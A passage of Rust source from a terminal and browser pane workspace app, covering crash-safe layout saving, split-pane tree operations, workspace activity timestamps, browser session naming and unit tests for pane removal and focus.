    if FAIL_DIR_SYNC.with(|fail| fail.replace(false)) {
        return Err(std::io::Error::other("injected directory sync failure"));
    }
    fs::File::open(dir)?.sync_all()
}

/// Move `from` to `to` without replacing anything already at `to`, and make
/// it durable before returning. The entry itself moves, so a link stays a
/// link.
fn move_no_clobber_durably(from: &Path, to: &Path) -> std::io::Result<()> {
    #[cfg(unix)]
    {
        // A hard link fails if `to` exists. It is made durable before the old
        // name is dropped, so a crash or a failed sync never leaves the file
        // with neither name; should dropping it fail, `to` still holds the
        // same file.
        fs::hard_link(from, to)?;
        let dir = to.parent().ok_or_else(|| std::io::Error::other("no folder"))?;
        sync_dir(dir)?;
        let _ = fs::remove_file(from);
        sync_dir(dir)
    }
    #[cfg(windows)]
    {
        use std::os::windows::ffi::OsStrExt;
        use windows_sys::Win32::Storage::FileSystem::{MoveFileExW, MOVEFILE_WRITE_THROUGH};
        let wide = |p: &Path| -> Vec<u16> { p.as_os_str().encode_wide().chain(Some(0)).collect() };
        let (source, destination) = (wide(from), wide(to));
        // Without MOVEFILE_REPLACE_EXISTING the move fails if `to` exists;
        // WRITE_THROUGH returns only once it is on disk.
        // SAFETY: both buffers are owned, NUL-terminated UTF-16 paths.
        if unsafe { MoveFileExW(source.as_ptr(), destination.as_ptr(), MOVEFILE_WRITE_THROUGH) } == 0 {
            return Err(std::io::Error::last_os_error());
        }
        Ok(())
    }
}

pub(crate) fn save_persisted_state(snapshot: &AppStateSnapshot) -> Result<(), String> {
    let path = persisted_layout_path().ok_or("No config directory for layout persistence")?;
    let base = RECOVERY_SAVE_BASE.lock().unwrap().clone();
    if let Some(recovery_base) = base {
        let snapshot = RecoverySnapshot { recovery_base, snapshot: persistable_snapshot(snapshot) };
        write_layout_to(&recovery_session_path(&path), &snapshot)
    } else {
        save_layout_to(&path, snapshot)
    }
}

fn save_layout_to(path: &Path, snapshot: &AppStateSnapshot) -> Result<(), String> {
    write_layout_to(path, &persistable_snapshot(snapshot))
}

fn write_layout_to(path: &Path, snapshot: &impl Serialize) -> Result<(), String> {
    if layout_saves_blocked() {
        return Err("Layout saving is paused: the unreadable layout could not be set aside".into());
    }
    let json = serde_json::to_vec_pretty(snapshot)
        .map_err(|error| format!("Failed to serialize layout state: {error}"))?;
    write_layout_bytes(path, &json)
}

fn write_layout_bytes(path: &Path, bytes: &[u8]) -> Result<(), String> {
    use std::io::Write;
    let parent = path.parent().ok_or("No parent directory for layout persistence")?;
    fs::create_dir_all(parent).map_err(|error| format!("Failed to create config dir: {error}"))?;

    // Same-directory temporary file keeps replacement atomic. A short write or
    // failed file sync leaves the previous layout untouched and the journal pending.
    let mut temporary = tempfile::NamedTempFile::new_in(parent)
        .map_err(|error| format!("Failed to create layout temporary file: {error}"))?;
    temporary
        .write_all(bytes)
        .and_then(|()| temporary.as_file().sync_all())
        .map_err(|error| format!("Failed to write/sync layout state: {error}"))?;
    publish_durably(temporary, path)
}

fn find_workspace_id_for_session(
    workspaces: &[WorkspaceSnapshot],
    target_session_id: &str,
) -> Option<WorkspaceId> {
    workspaces.iter().find_map(|workspace| {
        let found = workspace
            .surfaces
            .iter()
            .any(|surface| find_terminal_pane_id(&surface.root, target_session_id).is_some());

        if found {
            Some(workspace.workspace_id.clone())
        } else {
            None
        }
    })
}

fn find_workspace_id_for_pane(
    workspaces: &[WorkspaceSnapshot],
    target_pane_id: &str,
) -> Option<WorkspaceId> {
    workspaces.iter().find_map(|workspace| {
        let found = workspace
            .surfaces
            .iter()
            .any(|surface| pane_tree_contains_pane(&surface.root, target_pane_id));

        if found {
            Some(workspace.workspace_id.clone())
        } else {
            None
        }
    })
}

fn current_time_ms() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|duration| duration.as_millis() as u64)
        .unwrap_or(0)
}

/// Signed ms epoch for the workspace activity stamps. They are `i64`
/// rather than `u64` because the boot backfill derives them from git
/// commit times, which git itself reports as signed seconds.
fn current_time_ms_signed() -> i64 {
    current_time_ms() as i64
}

/// Record that an agent just did real work in `workspace_id`.
///
/// Kept as a free function taking `&mut AppStateSnapshot` so the pane
/// status writers can call it while already holding the state lock —
/// re-entering the mutex from a `&self` method would deadlock.
fn stamp_workspace_activity(snapshot: &mut AppStateSnapshot, workspace_id: &WorkspaceId) {
    if let Some(workspace) = snapshot
        .workspaces
        .iter_mut()
        .find(|workspace| workspace.workspace_id == *workspace_id)
    {
        workspace.last_active_at = Some(current_time_ms_signed());
    }
}

/// Best-effort "when did anything last happen in this checkout", used
/// only to seed `last_active_at` for workspaces persisted before that
/// field existed.
///
/// Prefers the checkout's last commit (git's own record of real work,
/// and stable across clones/reinstalls) and falls back to the
/// directory's mtime. Returns `None` — never `now` — when the path is
/// gone, is not a repo, or git fails: a fabricated "just active" stamp
/// would quietly exempt genuinely stale work from the idle sweep
/// forever, whereas `None` reads as "unknown" and simply declines to
/// sweep.
fn derive_last_activity_ms(path: &Path) -> Option<i64> {
    if !path.is_dir() {
        return None;
    }
    last_commit_ms(path).or_else(|| directory_mtime_ms(path))
}

/// Commit time of `HEAD` in ms. A non-repo, an unborn `HEAD`, or a
/// missing git binary all surface as `None` rather than an error,
/// because the only caller is a best-effort backfill that must never
/// take the app down with it.
fn last_commit_ms(path: &Path) -> Option<i64> {
    let output = crate::git::git_command()
        .args(["log", "-1", "--format=%ct"])
        .current_dir(path)
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let seconds: i64 = String::from_utf8_lossy(&output.stdout).trim().parse().ok()?;
    seconds.checked_mul(1000)
}

fn directory_mtime_ms(path: &Path) -> Option<i64> {
    let modified = std::fs::metadata(path).ok()?.modified().ok()?;
    let millis = modified
        .duration_since(std::time::UNIX_EPOCH)
        .ok()?
        .as_millis();
    i64::try_from(millis).ok()
}

fn normalize_url(url: &str) -> String {
    let trimmed = url.trim();
    // Don't prepend https:// if the URL already has any scheme
    if trimmed.contains("://") || trimmed.starts_with("data:") || trimmed.starts_with("about:") {
        return trimmed.to_string();
    }
    format!("https://{trimmed}")
}

fn layout_shell_count(layout: &WorkspacePresetLayout) -> usize {
    match layout {
        WorkspacePresetLayout::Single => 1,
        WorkspacePresetLayout::Pair => 2,
        WorkspacePresetLayout::Quad => 4,
        WorkspacePresetLayout::Six => 6,
        WorkspacePresetLayout::Eight => 8,
        WorkspacePresetLayout::ShellBrowser => 1,
        WorkspacePresetLayout::Empty => 0,
    }
}

fn build_workspace_layout(
    layout: &WorkspacePresetLayout,
    session_ids: &[SessionId],
    browser_id: Option<&BrowserId>,
) -> PaneNodeSnapshot {
    match layout {
        WorkspacePresetLayout::Single => terminal_node(&session_ids[0], 0),
        WorkspacePresetLayout::Pair => split_node(
            SplitDirection::Horizontal,
            vec![
                terminal_node(&session_ids[0], 0),
                terminal_node(&session_ids[1], 1),
            ],
        ),
        WorkspacePresetLayout::Quad => split_node(
            SplitDirection::Vertical,
            vec![
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[0], 0),
                        terminal_node(&session_ids[1], 1),
                    ],
                ),
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[2], 2),
                        terminal_node(&session_ids[3], 3),
                    ],
                ),
            ],
        ),
        WorkspacePresetLayout::Six => split_node(
            SplitDirection::Vertical,
            vec![
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[0], 0),
                        terminal_node(&session_ids[1], 1),
                        terminal_node(&session_ids[2], 2),
                    ],
                ),
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[3], 3),
                        terminal_node(&session_ids[4], 4),
                        terminal_node(&session_ids[5], 5),
                    ],
                ),
            ],
        ),
        WorkspacePresetLayout::Eight => split_node(
            SplitDirection::Vertical,
            vec![
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[0], 0),
                        terminal_node(&session_ids[1], 1),
                        terminal_node(&session_ids[2], 2),
                        terminal_node(&session_ids[3], 3),
                    ],
                ),
                split_node(
                    SplitDirection::Horizontal,
                    vec![
                        terminal_node(&session_ids[4], 4),
                        terminal_node(&session_ids[5], 5),
                        terminal_node(&session_ids[6], 6),
                        terminal_node(&session_ids[7], 7),
                    ],
                ),
            ],
        ),
        WorkspacePresetLayout::ShellBrowser => split_node(
            SplitDirection::Horizontal,
            vec![
                terminal_node(&session_ids[0], 0),
                browser_node(
                    browser_id.expect("browser layout requires browser session"),
                    0,
                ),
            ],
        ),
        WorkspacePresetLayout::Empty => {
            // `create_workspace_with_layout` short-circuits the Empty
            // variant before reaching this helper; if we ever land
            // here it means the short-circuit has been bypassed.
            unreachable!(
                "build_workspace_layout should not be called with Empty — \
                 create_workspace_with_layout short-circuits that variant \
                 to `create_empty_workspace_at_path`"
            )
        }
    }
}

fn terminal_node(session_id: &SessionId, index: usize) -> PaneNodeSnapshot {
    PaneNodeSnapshot::Terminal {
        pane_id: PaneId(next_id("pane")),
        session_id: session_id.clone(),
        title: format!("Terminal {}", index + 1),
    }
}

fn browser_node(browser_id: &BrowserId, index: usize) -> PaneNodeSnapshot {
    PaneNodeSnapshot::Browser {
        pane_id: PaneId(next_id("pane")),
        browser_id: browser_id.clone(),
        title: format!("Browser {}", index + 1),
    }
}

fn split_node(direction: SplitDirection, children: Vec<PaneNodeSnapshot>) -> PaneNodeSnapshot {
    PaneNodeSnapshot::Split {
        pane_id: PaneId(next_id("pane")),
        direction,
        child_sizes: normalize_sizes(vec![1.0 / children.len() as f32; children.len()]),
        children,
    }
}

fn rightmost_leaf_pane_id(root: &PaneNodeSnapshot) -> Option<PaneId> {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => Some(pane_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => {
            children.last().and_then(rightmost_leaf_pane_id)
        }
    }
}

fn active_workspace_surface_indices(snapshot: &AppStateSnapshot) -> Option<(usize, usize)> {
    let workspace_index = snapshot
        .workspaces
        .iter()
        .position(|workspace| workspace.workspace_id == snapshot.active_workspace_id)?;
    let surface_index = snapshot
        .workspaces
        .get(workspace_index)?
        .surfaces
        .iter()
        .position(|surface| {
            surface.surface_id == snapshot.workspaces[workspace_index].active_surface_id
        })?;
    Some((workspace_index, surface_index))
}

fn update_split_sizes(
    root: &mut PaneNodeSnapshot,
    target_pane_id: &str,
    child_sizes: Vec<f32>,
) -> bool {
    match root {
        PaneNodeSnapshot::Split {
            pane_id,
            child_sizes: existing_sizes,
            children,
            ..
        } if pane_id.0 == target_pane_id => {
            if child_sizes.len() != children.len() {
                return false;
            }

            *existing_sizes = normalize_sizes(child_sizes);
            true
        }
        PaneNodeSnapshot::Split { children, .. } => children
            .iter_mut()
            .any(|child| update_split_sizes(child, target_pane_id, child_sizes.clone())),
        _ => false,
    }
}

fn nudge_active_pane_size(
    root: &mut PaneNodeSnapshot,
    active_pane_id: &PaneId,
    delta: f32,
) -> bool {
    match root {
        PaneNodeSnapshot::Split {
            child_sizes,
            children,
            ..
        } => {
            let active_child_index = children
                .iter()
                .position(|child| pane_contains_leaf(child, active_pane_id));

            if let Some(index) = active_child_index {
                if children.len() >= 2 {
                    let neighbor_index = if index == 0 { 1 } else { index - 1 };
                    let min_size = 0.1f32;
                    let new_current = (child_sizes[index] + delta).max(min_size);
                    let delta_applied = new_current - child_sizes[index];
                    let new_neighbor = (child_sizes[neighbor_index] - delta_applied).max(min_size);
                    let neighbor_adjustment = child_sizes[neighbor_index] - new_neighbor;

                    child_sizes[index] += neighbor_adjustment;
                    child_sizes[neighbor_index] = new_neighbor;
                    *child_sizes = normalize_sizes(child_sizes.clone());
                    return true;
                }

                for child in children.iter_mut() {
                    if nudge_active_pane_size(child, active_pane_id, delta) {
                        return true;
                    }
                }
            }

            children
                .iter_mut()
                .any(|child| nudge_active_pane_size(child, active_pane_id, delta))
        }
        _ => false,
    }
}

fn pane_contains_leaf(root: &PaneNodeSnapshot, target_pane_id: &PaneId) -> bool {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => pane_id == target_pane_id,
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .any(|child| pane_contains_leaf(child, target_pane_id)),
    }
}

fn pane_tree_contains_pane(root: &PaneNodeSnapshot, target_pane_id: &str) -> bool {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => pane_id.0 == target_pane_id,
        PaneNodeSnapshot::Split {
            pane_id, children, ..
        } => {
            pane_id.0 == target_pane_id
                || children
                    .iter()
                    .any(|child| pane_tree_contains_pane(child, target_pane_id))
        }
    }
}

fn collect_leaf_pane_ids(root: &PaneNodeSnapshot) -> Vec<PaneId> {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => vec![pane_id.clone()],
        PaneNodeSnapshot::Split { children, .. } => {
            children.iter().flat_map(collect_leaf_pane_ids).collect()
        }
    }
}

fn first_leaf_pane_id(root: &PaneNodeSnapshot) -> Option<PaneId> {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => Some(pane_id.clone()),
        PaneNodeSnapshot::Split { children, .. } => children.iter().find_map(first_leaf_pane_id),
    }
}

/// Pick the pane to focus after `removed` is closed. If a *different* pane was
/// closed, keep the current `active` pane; if the active pane itself was
/// closed, move to the next pane in leaf order, falling back to the previous
/// one — instead of jumping focus to the leftmost leaf. `ordered` is the leaf
/// order *before* removal (so `removed` is still present in it).
fn active_id_after_removal(ordered: &[PaneId], active: &PaneId, removed: &str) -> Option<PaneId> {
    if active.0 != removed {
        return Some(active.clone());
    }
    let idx = ordered.iter().position(|p| p.0 == removed)?;
    ordered
        .get(idx + 1)
        .cloned()
        .or_else(|| idx.checked_sub(1).and_then(|prev| ordered.get(prev).cloned()))
}

fn clone_pane_node(root: &PaneNodeSnapshot, target_pane_id: &str) -> Option<PaneNodeSnapshot> {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. }
            if pane_id.0 == target_pane_id =>
        {
            Some(root.clone())
        }
        PaneNodeSnapshot::Split { children, .. } => children
            .iter()
            .find_map(|child| clone_pane_node(child, target_pane_id)),
        _ => None,
    }
}

fn with_pane_id(node: PaneNodeSnapshot, pane_id: PaneId) -> PaneNodeSnapshot {
    match node {
        PaneNodeSnapshot::Terminal {
            session_id, title, ..
        } => PaneNodeSnapshot::Terminal {
            pane_id,
            session_id,
            title,
        },
        PaneNodeSnapshot::Browser {
            browser_id, title, ..
        } => PaneNodeSnapshot::Browser {
            pane_id,
            browser_id,
            title,
        },
        PaneNodeSnapshot::AgentChat {
            title,
            thread_id,
            provider,
            cwd,
            ..
        } => PaneNodeSnapshot::AgentChat {
            pane_id,
            title,
            thread_id,
            provider,
            cwd,
        },
        PaneNodeSnapshot::Split {
            direction,
            child_sizes,
            children,
            ..
        } => PaneNodeSnapshot::Split {
            pane_id,
            direction,
            child_sizes,
            children,
        },
    }
}

fn replace_pane_node(
    root: &mut PaneNodeSnapshot,
    target_pane_id: &str,
    replacement: PaneNodeSnapshot,
) -> bool {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. }
            if pane_id.0 == target_pane_id =>
        {
            *root = replacement;
            true
        }
        PaneNodeSnapshot::Split { children, .. } => children
            .iter_mut()
            .any(|child| replace_pane_node(child, target_pane_id, replacement.clone())),
        _ => false,
    }
}

fn pane_id_from_node(node: &PaneNodeSnapshot) -> PaneId {
    match node {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. } => pane_id.clone(),
        PaneNodeSnapshot::Split { pane_id, .. } => pane_id.clone(),
    }
}

fn find_pane_location(workspaces: &[WorkspaceSnapshot], pane_id: &str) -> Option<(usize, usize)> {
    for (workspace_index, workspace) in workspaces.iter().enumerate() {
        for (surface_index, surface) in workspace.surfaces.iter().enumerate() {
            if pane_tree_contains_pane(&surface.root, pane_id) {
                return Some((workspace_index, surface_index));
            }
        }
    }

    None
}

fn insert_split_at_pane(
    root: &mut PaneNodeSnapshot,
    target_pane_id: &str,
    split_pane_id: PaneId,
    direction: SplitDirection,
    new_node: PaneNodeSnapshot,
) -> bool {
    insert_split_at_pane_with_behavior(
        root,
        target_pane_id,
        split_pane_id,
        direction,
        new_node,
        WorkspaceInsertBehavior::Horizontal,
    )
}

fn insert_split_at_pane_with_behavior(
    root: &mut PaneNodeSnapshot,
    target_pane_id: &str,
    split_pane_id: PaneId,
    direction: SplitDirection,
    new_node: PaneNodeSnapshot,
    behavior: WorkspaceInsertBehavior,
) -> bool {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. }
            if pane_id.0 == target_pane_id =>
        {
            let previous = root.clone();
            *root = PaneNodeSnapshot::Split {
                pane_id: split_pane_id,
                direction,
                child_sizes: vec![0.5, 0.5],
                children: vec![previous, new_node],
            };
            true
        }
        PaneNodeSnapshot::Split {
            child_sizes,
            children,
            ..
        } => {
            if matches!(behavior, WorkspaceInsertBehavior::Smart)
                && direction == SplitDirection::Horizontal
            {
                if let Some((_, target_child)) = children
                    .iter_mut()
                    .enumerate()
                    .find(|(_, child)| pane_tree_contains_pane(child, target_pane_id))
                {
                    match target_child {
                        PaneNodeSnapshot::Terminal { .. }
                        | PaneNodeSnapshot::Browser { .. }
                        | PaneNodeSnapshot::AgentChat { .. } => {
                            let existing_child = target_child.clone();
                            let nested_split_id = PaneId(next_id("pane"));
                            *target_child = PaneNodeSnapshot::Split {
                                pane_id: nested_split_id,
                                direction: SplitDirection::Vertical,
                                child_sizes: vec![0.5, 0.5],
                                children: vec![existing_child, new_node],
                            };
                            return true;
                        }
                        PaneNodeSnapshot::Split {
                            direction: child_direction,
                            child_sizes: nested_sizes,
                            children: nested_children,
                            ..
                        } if *child_direction == SplitDirection::Vertical
                            && nested_children.len() < 2 =>
                        {
                            nested_children.push(new_node);
                            *nested_sizes = rebalance_sizes(nested_sizes, nested_children.len());
                            return true;
                        }
                        PaneNodeSnapshot::Split { .. } => {
                            if insert_split_at_pane_with_behavior(
                                target_child,
                                target_pane_id,
                                split_pane_id.clone(),
                                direction.clone(),
                                new_node.clone(),
                                behavior.clone(),
                            ) {
                                *child_sizes = rebalance_sizes(child_sizes, children.len());
                                return true;
                            }
                        }
                    }
                }
            }

            let inserted = children.iter_mut().any(|child| {
                insert_split_at_pane_with_behavior(
                    child,
                    target_pane_id,
                    split_pane_id.clone(),
                    direction.clone(),
                    new_node.clone(),
                    behavior.clone(),
                )
            });

            if inserted {
                *child_sizes = rebalance_sizes(child_sizes, children.len());
            }
            inserted
        }
        _ => false,
    }
}

fn remove_pane_from_tree(
    root: &PaneNodeSnapshot,
    target_pane_id: &str,
) -> Option<PaneNodeSnapshot> {
    match root {
        PaneNodeSnapshot::Terminal { pane_id, .. }
        | PaneNodeSnapshot::Browser { pane_id, .. }
        | PaneNodeSnapshot::AgentChat { pane_id, .. }
            if pane_id.0 == target_pane_id =>
        {
            None
        }
        PaneNodeSnapshot::Terminal { .. }
        | PaneNodeSnapshot::Browser { .. }
        | PaneNodeSnapshot::AgentChat { .. } => Some(root.clone()),
        PaneNodeSnapshot::Split {
            pane_id,
            direction,
            child_sizes,
            children,
        } => {
            let mut remaining_children: Vec<PaneNodeSnapshot> = Vec::new();
            let mut kept: Vec<usize> = Vec::new();
            for (i, child) in children.iter().enumerate() {
                if let Some(new_child) = remove_pane_from_tree(child, target_pane_id) {
                    remaining_children.push(new_child);
                    kept.push(i);
                }
            }

            match remaining_children.len() {
                0 => None,
                1 => remaining_children.into_iter().next(),
                _ => Some(PaneNodeSnapshot::Split {
                    pane_id: pane_id.clone(),
                    direction: direction.clone(),
                    child_sizes: retained_sizes(child_sizes, &kept),
                    children: remaining_children,
                }),
            }
        }
    }
}

/// Build a stable browser session name from a workspace cwd so that
/// agent-browser's storage state (cookies, localStorage) persists across
/// app restarts. Uses the directory basename plus a short hash for uniqueness.
///
/// agent-browser turns the session name into a Unix domain socket path
/// (`<socket_dir>/<session>.sock`) and rejects it once that path exceeds
/// the platform `sun_path` limit (~103 bytes). For codemux-managed
/// worktrees the directory basename *is* the git branch name, which is
/// unbounded — a long branch like
/// `feature/add-integration-tests-for-the-browser-pane` overflows the
/// socket path and breaks `codemux browser` entirely for that workspace.
/// Cap the human-readable portion so the full session name stays well
/// under both that limit and agent-browser's own 1–64 char cap, while
/// the hash (computed over the *full* cwd) keeps it stable and unique.
pub(crate) fn stable_browser_session_name(cwd: &str) -> String {
    use std::collections::hash_map::DefaultHasher;
    use std::hash::{Hash, Hasher};

    /// Max bytes of branch/dir name kept in the session name. With the
    /// `ws-` prefix (3) and `-<6 hex>` hash suffix (7) this caps the
    /// whole session name at 42 bytes, leaving ~56 bytes of headroom for
    /// the socket directory before the ~103-byte `sun_path` limit.
    const MAX_DIR_NAME: usize = 32;

    let dir_name = std::path::Path::new(cwd)
        .file_name()
        .and_then(|n| n.to_str())
        .unwrap_or("default");
    let mut hasher = DefaultHasher::new();
    cwd.hash(&mut hasher);
    let hash = hasher.finish();
    // The basename is a branch or folder name a pull-request author can
    // choose, and the session name ends up in agent-browser argv and file
    // names. Keep only `[A-Za-z0-9_-]`; the hash over the full cwd still
    // keeps names that map to the same text apart.
    let mut short_name: String = dir_name
        .chars()
        .map(|c| {
            if c.is_ascii_alphanumeric() || matches!(c, '_' | '-') {
                c
            } else {
                '-'
            }
        })
        .take(MAX_DIR_NAME)
        .collect();
    if short_name.is_empty() {
        short_name.push_str("default");
    }
    format!("ws-{}-{:06x}", short_name, hash & 0xFFFFFF)
}

fn valid_browser_session_name(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && name.bytes().all(|ch| ch.is_ascii_alphanumeric() || matches!(ch, b'-' | b'_'))
}

fn next_id(prefix: &str) -> String {
    // Scrollback and sync rows can outlive the layout that allocated their IDs.
    // A restored snapshot cannot tell us which IDs are free to reuse.
    format!("{prefix}-r{}", uuid::Uuid::new_v4().simple())
}

#[cfg(test)]
mod tests {
    use super::*;

    // ── Default workspace titles ────────────────────────────────────
    //
    // "Open project" / "Clone" / "New project" have no branch and no
    // first prompt, so whatever these produce is what the user lives
    // with permanently.

    #[test]
    fn default_title_uses_the_directory_name() {
        assert_eq!(
            AppStateStore::default_workspace_title(Path::new("/home/u/projects/codemux"), 58),
            "codemux"
        );
    }

    #[test]
    fn default_title_ignores_a_trailing_slash() {
        assert_eq!(
            AppStateStore::default_workspace_title(Path::new("/home/u/projects/codemux/"), 58),
            "codemux"
        );
    }

    #[test]
    fn default_title_falls_back_to_the_ordinal_without_a_usable_name() {
        // Filesystem root and empty paths have no final component.
        assert_eq!(
            AppStateStore::default_workspace_title(Path::new("/"), 58),
            "Workspace 58"
        );
        assert_eq!(
            AppStateStore::default_workspace_title(Path::new(""), 7),
            "Workspace 7"
        );
    }

    #[test]
    fn created_workspace_is_titled_after_its_directory() {
        let store = AppStateStore::default();
        let id = store.create_empty_workspace_at_path(PathBuf::from("/home/u/projects/codemux"));
        let snapshot = store.snapshot();
        let ws = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == id)
            .expect("workspace exists");
        assert_eq!(ws.title, "codemux");
    }

    fn sample_split_tree() -> PaneNodeSnapshot {
        PaneNodeSnapshot::Split {
            pane_id: PaneId("pane-root".into()),
            direction: SplitDirection::Vertical,
            child_sizes: vec![0.5, 0.5],
            children: vec![
                PaneNodeSnapshot::Terminal {
                    pane_id: PaneId("pane-a".into()),
                    session_id: SessionId("session-a".into()),
                    title: "A".into(),
                },
                PaneNodeSnapshot::Terminal {
                    pane_id: PaneId("pane-b".into()),
                    session_id: SessionId("session-b".into()),
                    title: "B".into(),
                },
            ],
        }
    }

    fn collect_leaf_payload_ids(root: &PaneNodeSnapshot) -> Vec<String> {
        match root {
            PaneNodeSnapshot::Terminal { session_id, .. } => {
                vec![format!("terminal:{}", session_id.0)]
            }
            PaneNodeSnapshot::Browser { browser_id, .. } => {
                vec![format!("browser:{}", browser_id.0)]
            }
            PaneNodeSnapshot::AgentChat { pane_id, .. } => {
                vec![format!("agent_chat:{}", pane_id.0)]
            }
            PaneNodeSnapshot::Split { children, .. } => {
                children.iter().flat_map(collect_leaf_payload_ids).collect()
            }
        }
    }

    fn swap_positions<T: Clone>(items: &[T], first: usize, second: usize) -> Vec<T> {
        let mut swapped = items.to_vec();
        swapped.swap(first, second);
        swapped
    }

    fn workspace_by_id<'a>(
        snapshot: &'a AppStateSnapshot,
        workspace_id: &WorkspaceId,
    ) -> &'a WorkspaceSnapshot {
        snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == *workspace_id)
            .unwrap()
    }

    fn assert_swap_invariants_for_workspace(store: &AppStateStore, workspace_id: &WorkspaceId) {
        let base_snapshot = store.snapshot();
        let base_workspace = workspace_by_id(&base_snapshot, workspace_id);
        let base_surface = &base_workspace.surfaces[0];
        let pane_ids = collect_leaf_pane_ids(&base_surface.root);
        let payload_ids = collect_leaf_payload_ids(&base_surface.root);

        assert_eq!(pane_ids.len(), payload_ids.len());

        for source_index in 0..pane_ids.len() {
            for target_index in 0..pane_ids.len() {
                if source_index == target_index {
                    continue;
                }

                store.replace_snapshot(base_snapshot.clone());
                store
                    .swap_panes(&pane_ids[source_index].0, &pane_ids[target_index].0)
                    .unwrap();

                let swapped_snapshot = store.snapshot();
                let swapped_surface = &workspace_by_id(&swapped_snapshot, workspace_id).surfaces[0];

                assert_eq!(
                    collect_leaf_payload_ids(&swapped_surface.root),
                    swap_positions(&payload_ids, source_index, target_index),
                    "unexpected leaf order for source index {source_index} and target index {target_index}"
                );
                assert!(pane_tree_contains_pane(
                    &swapped_surface.root,
                    &swapped_surface.active_pane_id.0,
                ));

                store
                    .swap_panes(&pane_ids[source_index].0, &pane_ids[target_index].0)
                    .unwrap();

                let restored_snapshot = store.snapshot();
                let restored_surface =
                    &workspace_by_id(&restored_snapshot, workspace_id).surfaces[0];
                assert_eq!(
                    collect_leaf_payload_ids(&restored_surface.root),
                    payload_ids
                );
            }
        }

        store.replace_snapshot(base_snapshot);
    }

    #[test]
    fn removing_terminal_collapses_split_tree() {
        let updated = remove_terminal_from_tree(&sample_split_tree(), "session-a").unwrap();

        match updated {
            PaneNodeSnapshot::Terminal { session_id, .. } => {
                assert_eq!(session_id.0, "session-b");
            }
            _ => panic!("expected collapsed terminal node"),
        }
    }

    fn terminal_leaf(pane: &str, session: &str) -> PaneNodeSnapshot {
        PaneNodeSnapshot::Terminal {
            pane_id: PaneId(pane.into()),
            session_id: SessionId(session.into()),
            title: pane.to_string(),
        }
    }

    fn custom_sized_triple_split() -> PaneNodeSnapshot {
        PaneNodeSnapshot::Split {
            pane_id: PaneId("pane-root".into()),
            direction: SplitDirection::Horizontal,
            child_sizes: vec![0.5, 0.3, 0.2],
            children: vec![
                terminal_leaf("pane-a", "session-a"),
                terminal_leaf("pane-b", "session-b"),
                terminal_leaf("pane-c", "session-c"),
            ],
        }
    }

    #[test]
    fn remove_pane_preserves_sibling_proportions() {
        let tree = custom_sized_triple_split();

        // Closing the last child keeps the first two at their 0.5:0.3 ratio
        // (renormalized to 0.625:0.375), not reset to equal 0.5:0.5.
        match remove_pane_from_tree(&tree, "pane-c").unwrap() {
            PaneNodeSnapshot::Split { child_sizes, children, .. } => {
                assert_eq!(children.len(), 2);
                assert!((child_sizes[0] - 0.625).abs() < 1e-4, "got {child_sizes:?}");
                assert!((child_sizes[1] - 0.375).abs() < 1e-4, "got {child_sizes:?}");
            }
            _ => panic!("expected split"),
        }

        // Closing the middle child keeps the outer two at their 0.5:0.2 ratio.
        match remove_pane_from_tree(&tree, "pane-b").unwrap() {
            PaneNodeSnapshot::Split { child_sizes, .. } => {
                assert!((child_sizes[0] - 0.5 / 0.7).abs() < 1e-4, "got {child_sizes:?}");
                assert!((child_sizes[1] - 0.2 / 0.7).abs() < 1e-4, "got {child_sizes:?}");
            }
            _ => panic!("expected split"),
        }
    }

    fn close_pane_with_root(active: &str, close: &str) -> String {
        let store = AppStateStore::default();
        let mut snap = store.snapshot();
        {
            let surface = &mut snap.workspaces[0].surfaces[0];
            surface.root = custom_sized_triple_split();
            surface.active_pane_id = PaneId(active.into());
        }
        store.replace_snapshot(snap);
        store.close_pane(close).unwrap();
        store.snapshot().workspaces[0].surfaces[0]
            .active_pane_id
            .0
            .clone()
    }

    #[test]
    fn close_active_pane_focuses_next_then_previous() {
        // Closing the active middle pane focuses the next (right) pane…
        assert_eq!(close_pane_with_root("pane-b", "pane-b"), "pane-c");
        // …and closing the active last pane focuses the previous one.
        assert_eq!(close_pane_with_root("pane-c", "pane-c"), "pane-b");
    }

    #[test]
    fn close_inactive_pane_keeps_focus() {
        // Closing a different pane must not move focus off the active pane.
        assert_eq!(close_pane_with_root("pane-b", "pane-a"), "pane-b");
        assert_eq!(close_pane_with_root("pane-b", "pane-c"), "pane-b");
    }
